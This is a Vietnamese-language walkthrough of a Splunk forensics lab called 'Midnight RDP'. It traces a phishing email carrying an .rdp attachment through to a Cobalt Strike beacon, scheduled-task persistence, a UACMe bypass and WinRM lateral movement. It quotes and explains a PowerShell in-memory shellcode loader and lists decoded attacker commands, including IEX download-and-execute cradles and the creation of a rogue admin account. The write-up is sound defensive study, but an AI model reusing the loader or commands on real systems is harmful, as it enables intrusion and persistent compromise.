# Midnight RDP

Reconstruct a sophisticated intrusion's timeline by correlating Windows Event, Sysmon, and PowerShell logs in Splunk, identifying RDP-based initial access, persistence, privilege escalation, and C2.

## Scenario

An IT employee at InfiniTech Solutions has reported unusual activity associated with their email account. Upon investigation, it was discovered that the employee's work credentials were leaked in a recent data breach.

The employee had used their work email to register for a third-party platform, which exposed their credentials. Threat actors leveraged these credentials to log in to the employee's corporate email account and send phishing emails to other employees within the organization.

**Your task** is to investigate the incident by analyzing logs, determining the scope of the attack, identifying if any users interacted with the phishing emails, and uncovering the impact of the phishing campaign on the network.

## Questions

### Initial Access

#### Q1: Which email account was compromised and used to launch the attack?

Bắt đầu bằng việc dò tổng quát để khoanh vùng gmail domain của công ty:

```jsx
source=/var/log/syslog From: *
```

![image.png](image.png)

Gmail Domain của công ty tìm được là `@infinitechsolutions.xyz`

```jsx
source=/var/log/syslog *@infinitechsolutions.xyz
```

![image.png](image%201.png)

Tìm được raw event của email, viết query dùng `rex` để lọc ra sender, receiver, subjects:

```jsx
source=/var/log/syslog *@infinitechsolutions.xyz
| rex field=_raw "<(?<sender>[^>]+)> -> <(?<receiver>[^>]+)>.*?Subject: \"(?<subject>[^\"]+)\""
| eval subject=replace(subject, "^Subject:\\s*", "")
| where isnotnull(sender) and isnotnull(receiver) and isnotnull(subject)
| table _time sender receiver subject
```

![image.png](image%202.png)

Sau khi lọc xong ta thu được chỉ còn 5 sự kiện với nhiều khả năng là phishing email từ tài khoản`twhite@infinitechsolutions.xyz` bị compromised, subjects được spam là `Urgent: Zero Trust Compliance Verification`

#### Q2: After identifying the compromised account, the attacker sent phishing emails to other employees within the organization. What are the names of those employees, sorted chronologically and separated by commas?

→ **`rnichols`**, **`llopez`**, **`gbaker`**, **`ahall`**

#### Q3: What is the name of the malicious attachment that was sent from the compromised account?

```jsx
amavis *Content-Type* 
(11/21/24 8:35:29.409 PM to 11/21/24 8:37:29.410 PM)
```

![image.png](image%203.png)

Amavis là logs về email traffic, lọc như vậy thì dễ tìm được manh mối mình cần hơn.

Các mail phishing ta tìm được ở trên đều được đính kèm file `cloud zerotrust compliance.rdp` 

#### Q4: Upon analyzing user interactions, which employee downloaded and executed the malicious attachment?

Đã có tên file, giờ dò Sysmon ID 11 để xem sự kiện tạo file:

```jsx
EventCode=11 *cloud zerotrust compliance.rdp* 
```

![image.png](image%204.png)

Thu được 1 event, file được tải về ở `C:\Users\rnichols\Downloads\cloud zerotrust compliance.rdp` vào `2024-11-21 20:45:23.520` bởi người dùng `rnichols` trên máy `IT01` bằng `edge` 

![image.png](image%205.png)

Từ đó tìm event ID 1 thì thấy file đã được thực thi bởi một tiến trình tên `mstsc.exe` 

`mstsc.exe` là tệp thực thi của ứng dụng Remote Desktop Connection (viết tắt của Microsoft Terminal Services Client) tích hợp sẵn trên Windows. Công cụ này dùng giao thức RDP (mặc định qua cổng TCP 3389) để kết nối và điều khiển máy tính từ xa hoặc máy chủ Remote Desktop Session Host. 

Có thể kết luận rằng file độc hại `cloud zerotrust compliance.rdp` được drop với mục đích đầu tiên là thiết lập Remote Access chứ không phải là Malware Payload như bình thường.

#### Q5: On the DC machine, a DLL beacon was executed by the attacker in memory. What is the SHA-256 hash of this malicious DLL file?

Đã thử tìm qua Event ID 1 trên Host=DC01 như không tìm thấy được process nào ghi lại commandline hay image mình cần tìm, chuyển sang Windows 4104 ghi lại PowerShell (Script Block Logging)

```jsx
host=DC01 EventCode=4104
```

![image.png](image%206.png)

Lọc theo ScriptBlockID để nhìn rõ hơn trình tự thực thi 

```jsx
host=DC01 EventCode=4104 405ceb5e-aafd-4479-8857-e5b1fb3ebf70
|table ScriptBlockTex
```

![image.png](image%207.png)

**A. Hàm** `func_get_proc_address`

```
function func_get_proc_address {
    Param ($var_module, $var_procedure)

    $var_unsafe_native_methods = (
        [AppDomain]::CurrentDomain.GetAssemblies() |
        Where-Object {
            $_.GlobalAssemblyCache -And
            $_.Location.Split('\\')[-1].Equals('System.dll')
        }
    ).GetType('Microsoft.Win32.UnsafeNativeMethods')

    $var_gpa = $var_unsafe_native_methods.GetMethod(
        'GetProcAddress',
        [Type[]] @(
            'System.Runtime.InteropServices.HandleRef',
            'string'
        )
    )

    return $var_gpa.Invoke(
        $null,
        @(
            [System.Runtime.InteropServices.HandleRef](
                New-Object System.Runtime.InteropServices.HandleRef(
                    (New-Object IntPtr),
                    ($var_unsafe_native_methods.GetMethod(
                        'GetModuleHandle'
                    )).Invoke($null, @($var_module))
                )
            ),
            $var_procedure
        )
    )
}
```

Đây là một trong những phần quan trọng nhất.

**Mục đích:** lấy địa chỉ của một Windows API trong bộ nhớ tiến trình.

Cơ chế hoạt động:

**1. AppDomain.GetAssemblies()**

Tìm các .NET assembly đang được load.

**2. System.dll**

Tìm assembly chứa `Microsoft.Win32.UnsafeNativeMethods`.

**3. GetModuleHandle()**

Lấy handle của module Windows đã được load.

**4. GetProcAddress()**

Lấy địa chỉ hàm được export từ module.

Ví dụ trong script:

```
func_get_proc_address kernel32.dll VirtualAlloc
```

Nó tìm địa chỉ của `VirtualAlloc` trong `kernel32.dll`.

Điều đáng chú ý là attacker không gọi API theo cách khai báo P/Invoke thông thường mà sử dụng .NET Reflection để truy cập các native method.

Đây là kỹ thuật dynamic API resolution.

**B. Hàm** `func_get_delegate_type`

```
function func_get_delegate_type {
    Param (
        [Parameter(Position = 0, Mandatory = $True)]
        [Type[]] $var_parameters,

        [Parameter(Position = 1)]
        [Type] $var_return_type = [Void]
    )

    $var_type_builder = [AppDomain]::CurrentDomain.
        DefineDynamicAssembly(...).
        DefineDynamicModule(...).
        DefineType(
            'MyDelegateType',
            'Class, Public, Sealed, AnsiClass, AutoClass',
            [System.MulticastDelegate]
        )

    $var_type_builder.DefineConstructor(...)
    $var_type_builder.DefineMethod('Invoke', ...)

    return $var_type_builder.CreateType()
}
```

Hàm này sử dụng `System.Reflection.Emit` để tạo một delegate type ngay trong runtime.

Khi đã có địa chỉ của một native function, PowerShell cần một cơ chế để gọi hàm tại địa chỉ đó với đúng kiểu tham số và kiểu trả về.

Ví dụ:

```
GetDelegateForFunctionPointer(
    $function_pointer,
    $delegate_type
)
```

Delegate đóng vai trò giao diện gọi native function.

Như vậy, hai hàm trên phối hợp với nhau:

| Hàm | Vai trò |
| --- | --- |
| `func_get_proc_address` | Tìm địa chỉ Windows API |
| `func_get_delegate_type` | Tạo kiểu delegate để gọi API |

Đây là nền tảng cho toàn bộ phần thực thi shellcode phía sau.

**C. Giải mã payload**

Đây là phần quan trọng thứ hai.

```
[Byte[]]$var_code =
    [System.Convert]::FromBase64String('...')
```

Biến `$var_code` được tạo từ một chuỗi Base64 rất dài.

Sau đó:

```
for ($x = 0; $x -lt $var_code.Count; $x++) {
    $var_code[$x] = $var_code[$x] -bxor 35
}
```

Mỗi byte được XOR với số thập phân 35, tương đương `0x23`.

Có hai thao tác khác nhau:

| Thao tác | Ý nghĩa |
| --- | --- |
| Base64 decoding | Chuyển chuỗi Base64 thành byte array |
| XOR 35 | De-obfuscate từng byte của payload |

Chúng ta biết payload là dữ liệu nhị phân được nhúng trong script. Nhưng chưa thể kết luận nó là Cobalt Strike, Metasploit hay một loại shellcode khác khi chưa phân tích byte array sau giải mã.

**D. Resolve** `VirtualAlloc`

```
$var_va =
    [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
        (func_get_proc_address kernel32.dll VirtualAlloc),
        (func_get_delegate_type @(
            [IntPtr],
            [UInt32],
            [UInt32],
            [UInt32]
        ) ([IntPtr]))
    )
```

Đoạn này kết hợp cả hai helper function.

Quá trình:

1. Tìm địa chỉ `VirtualAlloc`.
2. Tạo delegate có đúng signature.
3. Chuyển function pointer thành delegate có thể gọi được.

Signature được định nghĩa tương ứng:

```
VirtualAlloc(
    IntPtr lpAddress,
    UInt32 dwSize,
    UInt32 flAllocationType,
    UInt32 flProtect
) -> IntPtr
```

**E. Cấp phát bộ nhớ thực thi**

```
$var_buffer = $var_va.Invoke(
    [IntPtr]::Zero,
    $var_code.Length,
    0x3000,
    0x40
)
```

| Tham số | Giá trị | Ý nghĩa |
| --- | --- | --- |
| `lpAddress` | `IntPtr.Zero` | Hệ điều hành chọn địa chỉ |
| `dwSize` | `$var_code.Length` | Kích thước payload |
| `flAllocationType` | `0x3000` | `MEM_COMMIT` + `MEM_RESERVE` |
| `flProtect` | `0x40` | `PAGE_EXECUTE_READWRITE` |

Đáng chú ý nhất: 0x40: `PAGE_EXECUTE_READWRITE` cho phép vùng nhớ đồng thời:

- Read – đọc dữ liệu.
- Write – ghi dữ liệu.
- Execute – thực thi mã.

Việc một tiến trình PowerShell cấp phát vùng nhớ RWX rồi ghi dữ liệu nhị phân vào đó là dấu hiệu rất đáng nghi của shellcode loader.

**F. Copy payload vào vùng nhớ**

```
[System.Runtime.InteropServices.Marshal]::Copy(
    $var_code,
    0,
    $var_buffer,
    $var_code.length
)
```

Thao tác này sao chép byte array đã giải mã vào vùng nhớ vừa được `VirtualAlloc` cấp phát.

Sau bước này:

- `$var_code`: chứa shellcode đã giải mã.
- `$var_buffer`: địa chỉ vùng nhớ chứa shellcode.
- Vùng nhớ được cấp quyền RWX.

**G. Thực thi shellcode**

```
$var_runme =
    [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
        $var_buffer,
        (func_get_delegate_type @([IntPtr]) ([Void]))
    )

$var_runme.Invoke([IntPtr]::Zero)
```

Đây là bước cuối cùng.

Script tạo delegate từ địa chỉ chứa shellcode rồi gọi delegate với tham số `IntPtr.Zero`.

Có thể mô tả luồng này là:

```
PowerShell process
       |
       v
Memory allocation
       |
       v
Copy decoded shellcode
       |
       v
Create delegate from memory address
       |
       v
Invoke shellcode
```

Copy tất cả script, đổi đoạn

```jsx
	$var_va = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((func_get_proc_address kernel32.dll VirtualAlloc), (func_get_delegate_type @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr])))
	$var_buffer = $var_va.Invoke([IntPtr]::Zero, $var_code.Length, 0x3000, 0x40)
	[System.Runtime.InteropServices.Marshal]::Copy($var_code, 0, $var_buffer, $var_code.length)

	$var_runme = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($var_buffer, (func_get_delegate_type @([IntPtr]) ([Void])))
	$var_runme.Invoke([IntPtr]::Zero)
```

thành:

```jsx
if ($null -eq $var_code -or $var_code.Length -eq 0) {
throw "Payload is empty or was not decoded."
}

$outputPath = Join-Path $PSScriptRoot "beacon.dll"

[System.IO.File]::WriteAllBytes($outputPath, $var_code)

Write-Host "[+] Payload saved successfully"
Write-Host "Path: $outputPath"
Write-Host "Size:$($var_code.Length) bytes"

Get-Item $outputPath | Select-Object FullName, Length
```

Để lấy file DLL mà tránh thực thi shell.

![image.png](image%208.png)

```jsx
Get-FileHash .\beacon.dll

Algorithm       Hash                                                                   Path                                                            
---------       ----                                                                   ----                                                            
SHA256          0EE6BC20A7F855D881CCE962DE09C77960EA5C85CA013E3D123FCE61109FF8C5       E:\lab\cyberdefend\ld-cd-writeups\Splunk\Midnight RPD\beacon.dll

```

### Persistence

#### Q6: Following the establishment of the malicious connection, a file was dropped onto the system. What is the name of this dropped file?

Từ thông tin ở câu 4 ta đã biết được Attacker dùng mstsc làm trung gian để remote vào IT01, tiến hành điều tra Sysmon ID 11 File Creation để tìm manh mối:

```jsx
EventCode=11 *mstsc* host=IT01 source=*sysmon*
```

![image.png](image%209.png)

Phát hiện 2 file:

`C:\Users\rnichols\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\ztssvc.exe`

`C:\Windows\System32\FxsTmp\fxsB5A5.tmp` 

Đáng chú ý hơn là file `ztssvc.exe` được đặt ở thư mục `\Startup` mang lại nhiều khả năng file này có chức năng để giữ persistence.

2 file có image là mstsc.exe cũng có nghĩa là attacker drop vào qua giao thức RDP.

#### Q7: To maintain long-term access, the attacker established a scheduled task on the compromised machine. What is the name of this task?

Để kiểm tra các service mới trên Windows, dùng 4698:

![image.png](image%2010.png)

Service được tạo sau khi host bị compromised tên Amazon Zero Trust Agent  với tác giả là `AD\rnichols`

```
<LogonTrigger>
    <StartBoundary>2024-11-21T13:11:00</StartBoundary>
    <Enabled>true</Enabled>
</LogonTrigger>
```

Task được thiết lập chạy khi có sự kiện đăng nhập.

Đây là cơ chế duy trì khả năng thực thi payload sau những lần logon tiếp theo.

```
<Exec>
    <Command>C:\Windows\System32\Amazon</Command>
    <Arguments>ZeroTrust Compl.exe</Arguments>
</Exec>
```

```
<Principal id="Author">
    <UserId>NT AUTHORITY\SYSTEM</UserId>
    <RunLevel>LeastPrivilege</RunLevel>
</Principal>
```

Task được cấu hình chạy dưới tài khoản:

```
NT AUTHORITY\SYSTEM
```

Đây là tài khoản đặc quyền cao của Windows.

#### Q8: As part of their persistence strategy, the attacker created a new user account. What is the name of this unauthorized account?

Trước đó ta đã tìm ra attacker sử dụng encoded Base64 powershell, thử tìm thêm process 1 với trường `EncodedCommand` xem có phát hiện thêm CommandLine nào đang bị che giấu không:

```jsx
host=IT01 EventCode=1 (EncodedCommand OR enc)
| sort _time
| table _time CommandLine
```

![image.png](image%2011.png)

Nhìn thoáng qua ta thấy được attacker đã tạo service ở câu 7 bằng lệnh
`"C:\Windows\system32\schtasks.exe" /create /tn "Amazon Zero Trust Agent" /tr "C:\Windows\System32\Amazon ZeroTrust Compl.exe" /sc onlogon /ru SYSTEM`

Số lượng lệnh khá ít và đều chỉ có 1 lớp Base64 nên ta sẽ giải mã hết một lượt luôn để nhìn rõ hơn.

#### Timeline

| _time | Decoded Command |
| --- | --- |
| 20:56:23 | `Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ConsentPromptBehaviorAdmin"` |
| 21:10:40 | `shell schtasks /create /tn "Amazon Zero Trust Agent" /tr "C:\Windows\System32\Amazon ZeroTrust Compl.exe" /sc onlogon /ru "SYSTEM"` |
| 21:11:13 | `schtasks /create /tn "Amazon Zero Trust Agent" /tr "C:\Windows\System32\Amazon ZeroTrust Compl.exe" /sc onlogon /ru "SYSTEM"` |
| 21:11:16 | `"C:\Windows\system32\schtasks.exe" /create /tn "Amazon Zero Trust Agent" /tr "C:\Windows\System32\Amazon ZeroTrust Compl.exe" /sc onlogon /ru SYSTEM` |
| 21:12:52 | `Get-ItemProperty -Path 'HKLM:\System\CoorentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections'` |
| 21:15:11 | `New-LocalUser "Adminstrator" -Password (ConvertTo-SecureString "xqt4CJQ9yfd-gvk@vnh" -AsPlainText -Force) -FullName "Administrator" -Description "Built-in Administrator Account"` |
| 21:16:52 | `"Administrators", "Remote Desktop Users" \| ForEach-Object { Add-LocalGroupMember -Group $_ -Member "Administrator" }` |
| 21:32:05 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:42067/')` |
| 21:37:34 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:45089/')` |
| 21:39:57 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:29697/')` |
| 21:43:37 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:16004/')` |
| 21:44:44 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:61948/')` |
| 21:55:24 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:60686/')` |
| 21:57:04 | `Set-Item WSMan:\localhost\Client\TrustedHosts -Value "10.10.10.55" -Force` |
| 21:58:50 | `Resolve-DnsName DC01.ad.infinitechsolutions.xyz` |
| 21:59:45 | `Set-Item WSMan:\localhost\Client\TrustedHosts -Value "DC01.ad.infinitechsolutions.xyz" -Force` |
| 22:00:59 | `IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:31910/')` |
|  |  |

→ `New-LocalUser "Adminstrator" -Password (ConvertTo-SecureString "xqt4CJQ9yfd-gvk@vnh" -AsPlainText -Force) -FullName "Administrator" -Description "Built-in Administrator Account"`

#### Q9: To facilitate remote access, the attacker modified Remote Desktop settings. What is the name of the registry key that controls whether Remote Desktop Protocol (RDP) connections are permitted?

`Get-ItemProperty -Path 'HKLM:\System\CoorentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections'`

**`fDenyTSConnections`** là một khóa thiết lập trong Windows (thường dùng dưới dạng giá trị DWORD trong Registry hoặc tham số trong cấu hình cài đặt tự động) để bật hoặc tắt tính năng Remote Desktop (RDP).

`0` : Cho phép kết nối Remote Desktop tới máy tính.

`1` : Từ chối Remote Desktop (thường là giá trị mặc định).

#### Q10: Further probing revealed a new user account created on the DC. What is the name of this account?

Phân tích Windows Event ID 4720: "A user account was created"

```jsx
EventCode=4720 host=DC01
| table _time SubjectUserName TargetUserName action
```

![image.png](image%2012.png)

Theo khoảng thời gian mà ta điều tra từ nãy đến giờ, có tài khoản `rniclos` được tạo bằng tài khoản `rnichols` , attacker cố tình typo “h” thành “l” nhằm làm rối quá trình điều tra cũng như cố giữ persistence lâu hơn nhờ việc giả mạo tài khoản hợp lệ trong domain.

### Privilege Escalation

#### Q11: Investigating the escalation technique, what are the last 6 bytes of the CLSID of the privileged COM interface that the attacker exploited?

Ở câu hỏi trước ta tìm được ztssvc.exe , một file khả nghi được attacker drop vào thư mục Startup, thử điều tra ID 11 xem nó có sinh ra tiếp file nào khi được thực thi không.

```jsx
EventCode=11 host=IT01 *ztssvc.exe* source=*sysmon*
```

![image.png](image%2013.png)

Ở đây ta lại tìm ra được thêm vài thông tin: tiến trình dùng ztssvc.exe sinh ra hoặc sửa đổi vị trí/tên file `Akagi64.exe` nằm trong `Startup` và `Amazon ZeroTrust Compl.exe` nằm trong thư mục `System32` - Cả 2 file đều nằm trong các thư mục nhạy cảm có thể phục vụ cho mục đích tấn công.

Amazon ZeroTrust Compl.exe không có thông tin bên ngoài nên tạm chuyển sang Akagi64.exe 

![image.png](image%2014.png)

Có thể thấy ngay tool này có vẻ thuộc về repo UACME với kỹ thuật tập trung vào bypass UAC - Hộp thoại yêu cầu nâng quyền để chạy executable.

Giờ điều tra ID 1 xem attacker đã khai thác gì với tool này:

```jsx
EventCode=1 host=IT01 *Akagi64.exe* source=*sysmon*
```

![image.png](image%2015.png)

![image.png](image%2016.png)

`akagi64.exe` được chạy với trường `43` kèm theo đó là tiến trình `ztssvc.exe` 

![image.png](image%2017.png)

43 ở đây có vẻ là mode tập trung vào Elevate COM interface.

| Field | Giá trị | Ý nghĩa |
| --- | --- | --- |
| Type | Elevated COM interface | Lạm dụng COM interface có khả năng elevated |
| Method | IColorDataProxy, ICMLuaUtil | Hai interface được sử dụng |
| Target(s) | Attacker defined | Payload do attacker xác định |
| Component(s) | Attacker defined | Component phụ thuộc cách triển khai |
| Implementation | `ucmDccwCOMMethod` | Tên hàm triển khai trong UACMe |
| Works from | Windows 7 (7600) | Phiên bản Windows bắt đầu được ghi nhận hỗ trợ |
| Fixed in | unfixed | Theo metadata của UACMe |
| Code status | Added in v2.8.3 | Được bổ sung từ UACMe 2.8.3 |

Ta sẽ thử tìm tiến trình có chứa `dllhost.exe` **,** tiến trình Windows dùng để host một số COM object chạy ngoài tiến trình gọi (out-of-process COM server). Nhưng để hiểu tại sao ta tìm nó trong lab này, cần đi từ cơ chế COM Activation.

Giả sử một chương trình muốn gọi một COM object:

```
Application
    |
    | CoCreateInstance(CLSID, ...)
    v
COM Runtime
    |
    | Xác định COM server cần chạy
    v
COM Server
```

Có hai trường hợp phổ biến:

- **In-process COM:** COM object được triển khai trong DLL và load trực tiếp vào tiến trình client.
- **Out-of-process COM:** COM object chạy trong một tiến trình riêng, giao tiếp với client thông qua COM/RPC.

Với một số out-of-process COM server, Windows sử dụng `dllhost.exe` làm tiến trình host. Đây là COM Surrogate.

Method 43 (`ucmDccwCOMMethod`) sử dụng hai COM interface:

- `ICMLuaUtil` thuộc COM class `CMSTPLUA`.
- `IColorDataProxy` thuộc COM class `ColorDataProxy`.

Đây là các COM interface có khả năng thực hiện thao tác với đặc quyền cao hơn trong ngữ cảnh UAC bypass.

Khi COM object được kích hoạt, Windows phải tìm và khởi chạy COM server tương ứng. Với COM server được cấu hình chạy thông qua surrogate, ta có thể quan sát `dllhost.exe`.

Vì vậy, trong quá trình điều tra method 43, `dllhost.exe` là một tiến trình đáng kiểm tra để tìm dấu vết COM activation.

```jsx
EventCode=1 host=IT01 *dllhost.exe* source=*sysmon*
```

![image.png](image%2018.png)

![image.png](image%2019.png)

```
C:\Windows\System32\DllHost.exe
    /Processid:{D2E7041B-2927-42FB-8E9F-7CE93B6DC937}
```

`/Processid` chỉ định AppID mà COM Surrogate đang host. Ta có thể dùng GUID này để pivot sang Registry, xác định COM server và class liên quan.

→ `7CE93B6DC937`

#### Q12: To escalate privileges, the attacker dropped another file on the system. What is the name of this file?

→ `Akagi64.exe` 

### Defense Evasion

#### Q13: The attacker sought to modify system behavior to weaken security settings. What is the name of the registry key that governs the User Account Control (UAC) prompt settings for administrative users?

![image.png](image%2020.png)

`ConsentPromptBehaviorAdmin` ****là Registry value quyết định cách Windows xử lý yêu cầu nâng quyền (elevation) đối với tài khoản thuộc nhóm Administrators.

Một số giá trị phổ biến:

| Giá trị | Hành vi |
| --- | --- |
| `0` | Elevate mà không hỏi người dùng |
| `1` | Yêu cầu thông tin đăng nhập trên Secure Desktop |
| `2` | Yêu cầu đồng ý trên Secure Desktop |
| `3` | Yêu cầu thông tin đăng nhập |
| `4` | Yêu cầu đồng ý |
| `5` | Yêu cầu đồng ý với non-Windows binaries |

Attacker đang dùng Get-ItemProperty để đọc giá trị của Registry này.

#### Q14: In an effort to avoid detection, the attacker moved the beacon to a protected system directory. What is the name of this relocated malicious file?

![image.png](image%2021.png)

→ `Amazon ZeroTrust Compl.exe` 

#### Q15: Determining the attacker’s first move on the compromised machine, what was the first command executed to gather system information?

Đã biết `ztssvc.exe` là beacon, chỉ cần tìm Event ID 1:

```jsx
EventCode=1 host=IT01 *ztssvc.exe* source=*sysmon*
| table _time CommandLine
```

![image.png](image%2022.png)

→ `C:\Windows\system32\cmd.exe /C whoami /groups`

### Lateral Movement

#### Q16: Which tool did the attacker use to move laterally to the DC?

![image.png](image%2023.png)

Command này cấu hình WinRM TrustedHosts để cho phép máy hiện tại kết nối tới `DC01.ad.infinitechsolutions.xyz`.

Để chứng minh, ta dò lại cả Sysmon ID 1 và Windows ID 4104 trên máy DC01 xem có chạy cmdlet với trường Invoke-Command hay không:

![image.png](image%2024.png)

Kết quả đã rõ, từ máy IT01 Attacker thực hiện lệnh leo ngang sang DC01 bằng lệnh Invoke-Command, tương đương với dùng `WinRM`.

### Command and Control

#### Q17: Tracing back the attacker's activities, what was the IP address from which the malicious emails were originally sent?

Quay lại ngay từ những câu đầu, ta đã biết `twhite@infinitechsolutions.xyz` là email account bị compromised, giờ chỉ cần dò lại syslog là sẽ tìm được sự kiện đăng nhập thành công chứa địa chỉ IP.

```jsx
source=/var/log/syslog *twhite@infinitechsolutions.xyz*
```

![image.png](image%2025.png)

Log đăng nhập Roundcube Webmail thành công:

```
11/21/24 8:09:29 PM
roundcube: Successful login for twhite@infinitechsolutions.xyz
(ID: 3) from 3.78.253.99 in session 6e5g9llehdqg5s0o
```

→ `3.78.253.99`

#### Q18: After the malicious attachment was executed, it established a connection to an external server. What is the specific endpoint that the malicious attachment communicated with?

Vì kết nối đã được thiết lập nên ta có thể điều tra Sysmon ID 3, đồng thời trước đó ta đã biết `mstsc.exe` được dùng để khai thác giao thức RDP, thử điều tra:

```jsx
host=IT01 source=*sysmon* EventCode=3 *mstsc.exe*
```

![image.png](image%2026.png)

![image.png](image%2027.png)

![image.png](image%2028.png)

![image.png](image%2029.png)

#### Q19: Analysis revealed that the dropped file functions as a Cobalt Strike beacon. What is the endpoint of the Command and Control (C&C) server that this beacon communicates with?

```jsx
host=IT01 source=*sysmon* EventCode=3 *ztssvc* 
| table DestinationIp, DestinationPort
```

![image.png](image%2030.png)

→ `3.78.244.11:8080`

#### Q20: Examining the DLL's configuration, what value is associated with the 'C2Server' key that directs the beacon's communication?

Ta đã có hash của DLL ở câu 5, đưa vào virustotal để tìm hiểu thêm:

![image.png](image%2031.png)

Đúng như nghi ngờ, đây là beacon của CobaltStrike.

![image.png](image%2032.png)

Đúng với các giao tiếp mạng tới C2 server ta vừa tìm ra.

→ `3.78.244.11, /dot.gif`

## Tổng quan chuỗi tấn công

### 1. Initial Compromise – Chiếm quyền tài khoản email

Kẻ tấn công thu thập được thông tin đăng nhập của nhân viên thông qua một vụ rò rỉ dữ liệu từ nền tảng bên thứ ba. Sau đó, chúng sử dụng thông tin này để đăng nhập thành công vào Roundcube Webmail bằng tài khoản `twhite@infinitechsolutions.xyz` từ địa chỉ IP `3.78.253.99` vào lúc `2024-11-21 20:09:29`.

Sau khi chiếm được quyền truy cập hộp thư, kẻ tấn công sử dụng tài khoản này để triển khai chiến dịch phishing nội bộ. Bốn nhân viên nhận được email có tiêu đề **"Urgent: Zero Trust Compliance Verification"**:

1. `rnichols`
2. `llopez`
3. `gbaker`
4. `ahall`

Các email đều đính kèm tệp độc hại có tên `cloud zerotrust compliance.rdp`.

### 2. Initial Access – Xâm nhập thông qua tệp RDP độc hại

Qua quá trình điều tra, xác định được `rnichols` là nhân viên đã tải tệp đính kèm về máy trạm `IT01`.

- **Tên file:** `cloud zerotrust compliance.rdp`
- **Đường dẫn:** `C:\Users\rnichols\Downloads\cloud zerotrust compliance.rdp`
- **Thời gian tải xuống:** `2024-11-21 20:45:23.520`
- **Tiến trình thực thi:** `mstsc.exe`

Tệp `.rdp` được mở bằng `mstsc.exe` – ứng dụng Remote Desktop Connection tích hợp sẵn trên Windows. Việc thực thi tệp này tạo ra đường truy cập thông qua giao thức Remote Desktop Protocol (RDP), mở đầu cho quá trình xâm nhập vào máy trạm.

### 3. Payload Deployment – Triển khai Cobalt Strike Beacon

Sau hoạt động RDP, các sự kiện Sysmon Event ID 11 ghi nhận những tệp đáng ngờ được tạo trên `IT01`, bao gồm:

- `ztssvc.exe` – được đặt trong thư mục Startup của người dùng.
- `fxsB5A5.tmp` – được tạo trong `C:\Windows\System32\FxsTmp`.

Đáng chú ý, `ztssvc.exe` được đặt trong thư mục Startup, cho thấy khả năng attacker đang thiết lập cơ chế tự động thực thi payload khi người dùng đăng nhập vào hệ thống.

Sau khi triển khai beacon, attacker bắt đầu thu thập thông tin về máy tính và ngữ cảnh bảo mật hiện tại. Lệnh reconnaissance đầu tiên được xác định là:

```
C:\Windows\system32\cmd.exe /C whoami /groups
```

Lệnh này liệt kê các nhóm bảo mật và quyền mà tài khoản hiện tại đang sở hữu.

### 4. Privilege Escalation – Vượt qua cơ chế UAC

Attacker triển khai `Akagi64.exe`, một công cụ thuộc dự án UACMe, sau đó thực thi với tham số `43`, tương ứng với phương thức `ucmDccwCOMMethod`.

Phương thức này lợi dụng các COM interface có khả năng thực hiện thao tác với đặc quyền cao hơn, bao gồm `IColorDataProxy` và `ICMLuaUtil`, nhằm vượt qua cơ chế User Account Control (UAC).

Sysmon Event ID 1 ghi nhận tiến trình COM Surrogate được khởi chạy với tham số:

```
C:\Windows\System32\DllHost.exe /Processid:{D2E7041B-2927-42FB-8E9F-7CE93B6DC937}
```

GUID này được sử dụng làm manh mối để đối chiếu với kỹ thuật COM-based UAC bypass mà UACMe triển khai.

### 5. Persistence – Thiết lập cơ chế duy trì truy cập

Attacker thiết lập nhiều cơ chế persistence nhằm duy trì quyền truy cập vào hệ thống.

**Tạo Scheduled Task**

Một scheduled task có tên `Amazon Zero Trust Agent` được tạo trên `IT01` với cấu hình:

- **Task name:** `Amazon Zero Trust Agent`
- **Trigger:** Khi người dùng đăng nhập (LogonTrigger)
- **Tài khoản thực thi:** `NT AUTHORITY\SYSTEM`
- **Executable:** `C:\Windows\System32\Amazon ZeroTrust Compl.exe`

Task này được cấu hình để thực thi payload trong những lần đăng nhập tiếp theo.

**Tạo tài khoản cục bộ trái phép**

Attacker sử dụng PowerShell để tạo tài khoản cục bộ có tên `Adminstrator`, sau đó thêm tài khoản này vào hai nhóm:

- `Administrators`
- `Remote Desktop Users`

Tên tài khoản có cách viết gần giống tài khoản mặc định `Administrator`, có khả năng nhằm ngụy trang tài khoản trái phép thành tài khoản hợp lệ.

**Tạo tài khoản Domain trái phép**

Trên Domain Controller, Windows Security Event ID `4720` ghi nhận một tài khoản đáng ngờ mới được tạo:

- **Tài khoản:** `rniclos`
- **Tài khoản thực hiện tạo:** `rnichols`

Tên `rniclos` có cách viết gần giống `rnichols`. Đây có thể là một cách ngụy trang nhằm khiến tài khoản trái phép khó bị phát hiện trong quá trình kiểm tra các tài khoản domain.

### 6. Defense Evasion – Di chuyển payload và kiểm tra cấu hình bảo mật

Attacker di chuyển beacon đến một thư mục hệ thống có vẻ đáng tin cậy hơn và sử dụng tên:

```
C:\Windows\System32\Amazon ZeroTrust Compl.exe
```

Việc sử dụng tên và vị trí giống thành phần phần mềm hợp lệ có thể giúp payload ít gây chú ý hơn khi kiểm tra hệ thống thông thường.

Ngoài ra, các sự kiện PowerShell cho thấy attacker đã truy vấn một số giá trị cấu hình bảo mật quan trọng:

- `ConsentPromptBehaviorAdmin` – kiểm soát cách Windows hiển thị UAC prompt khi tài khoản quản trị thực hiện thao tác nâng quyền.
- `fDenyTSConnections` – kiểm soát việc từ chối hay cho phép các kết nối Remote Desktop đến máy tính.

Cần lưu ý rằng các lệnh được ghi nhận sử dụng `Get-ItemProperty`, tức là chỉ đọc giá trị Registry. Những sự kiện này chứng minh attacker đã kiểm tra cấu hình, nhưng chưa đủ để kết luận chúng đã thực sự thay đổi hoặc vô hiệu hóa các thiết lập đó.

